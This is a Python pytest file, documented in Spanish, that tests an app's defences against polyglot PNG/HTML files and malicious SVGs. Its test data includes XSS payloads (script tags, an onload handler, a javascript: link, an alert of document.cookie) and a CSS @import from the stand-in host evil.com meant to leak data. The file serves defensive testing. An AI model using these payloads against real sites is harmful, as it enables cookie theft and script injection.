"""Pruebas adversariales: Neutralización de archivos híbridos y políglotas (FR-006).

Valida que el procesador de medios y los detectores de tipo MIME neutralicen
archivos políglotas (PNG+HTML, GIF+JS, SVG con scripts incrustados o eventos onload),
impidiendo la ejecución arbitraria de scripts en el contexto de la aplicación.
"""
from __future__ import annotations

import pytest

from app.errors import UnsupportedMediaTypeError
from app.media_security import detect_mime_type, get_media_response_headers, sanitize_svg
from tests.adversarial.adversarial_fixtures import create_polyglot_png_html


def test_html_disguised_as_svg_rejected():
    """Verifica que un archivo HTML con encabezado doctype o etiqueta html no sea clasificado como SVG."""
    fake_svg = b"<!DOCTYPE html><html><body><script>alert('pwned')</script></body></html>"
    mime = detect_mime_type(fake_svg)
    assert mime is None, f"HTML fue erróneamente clasificado como: {mime}"


def test_polyglot_png_html_mime_and_sanitization():
    """Verifica el tratamiento de un políglota PNG que transporta scripts en bloques tEXt."""
    polyglot_bytes = create_polyglot_png_html("<script>alert(document.cookie)</script>")
    mime = detect_mime_type(polyglot_bytes)
    assert mime == "image/png"

    # La entrega de imágenes debe contar con nosniff para impedir que el navegador lo ejecute como HTML
    headers = get_media_response_headers(mime, "banner.png")
    assert headers.get("X-Content-Type-Options") == "nosniff"


@pytest.mark.parametrize(
    "hostile_svg",
    [
        b"<svg xmlns=\"http://www.w3.org/2000/svg\"><script>alert(1)</script><circle cx=\"50\" cy=\"50\" r=\"40\"/></svg>",
        b"<svg xmlns=\"http://www.w3.org/2000/svg\" onload=\"alert(1)\"><rect width=\"100\" height=\"100\"/></svg>",
        b"<svg xmlns=\"http://www.w3.org/2000/svg\"><a href=\"javascript:alert(1)\"><text>Click</text></a></svg>",
        b"<svg xmlns=\"http://www.w3.org/2000/svg\"><style>@import 'http://evil.com/leak.css';</style></svg>",
        b"<svg xmlns=\"http://www.w3.org/2000/svg\"><foreignObject width=\"100\" height=\"100\"><body xmlns=\"http://www.w3.org/1999/xhtml\"><script>alert(1)</script></body></foreignObject></svg>",
    ],
)
def test_svg_script_and_event_stripping(hostile_svg: bytes):
    """Verifica que sanitize_svg neutralice cualquier directiva ejecutable en SVG."""
    sanitized = sanitize_svg(hostile_svg)

    # Aserciones deterministas de neutralización
    assert b"<script" not in sanitized.lower()
    assert b"onload" not in sanitized.lower()
    assert b"javascript:" not in sanitized.lower()
    assert b"@import" not in sanitized.lower()

    # Y las cabeceras para SVG deben imponer CSP default-src 'none' y attachment
    headers = get_media_response_headers("image/svg+xml", "icon.svg")
    assert "default-src 'none'" in headers["Content-Security-Policy"]
    assert "attachment" in headers["Content-Disposition"]
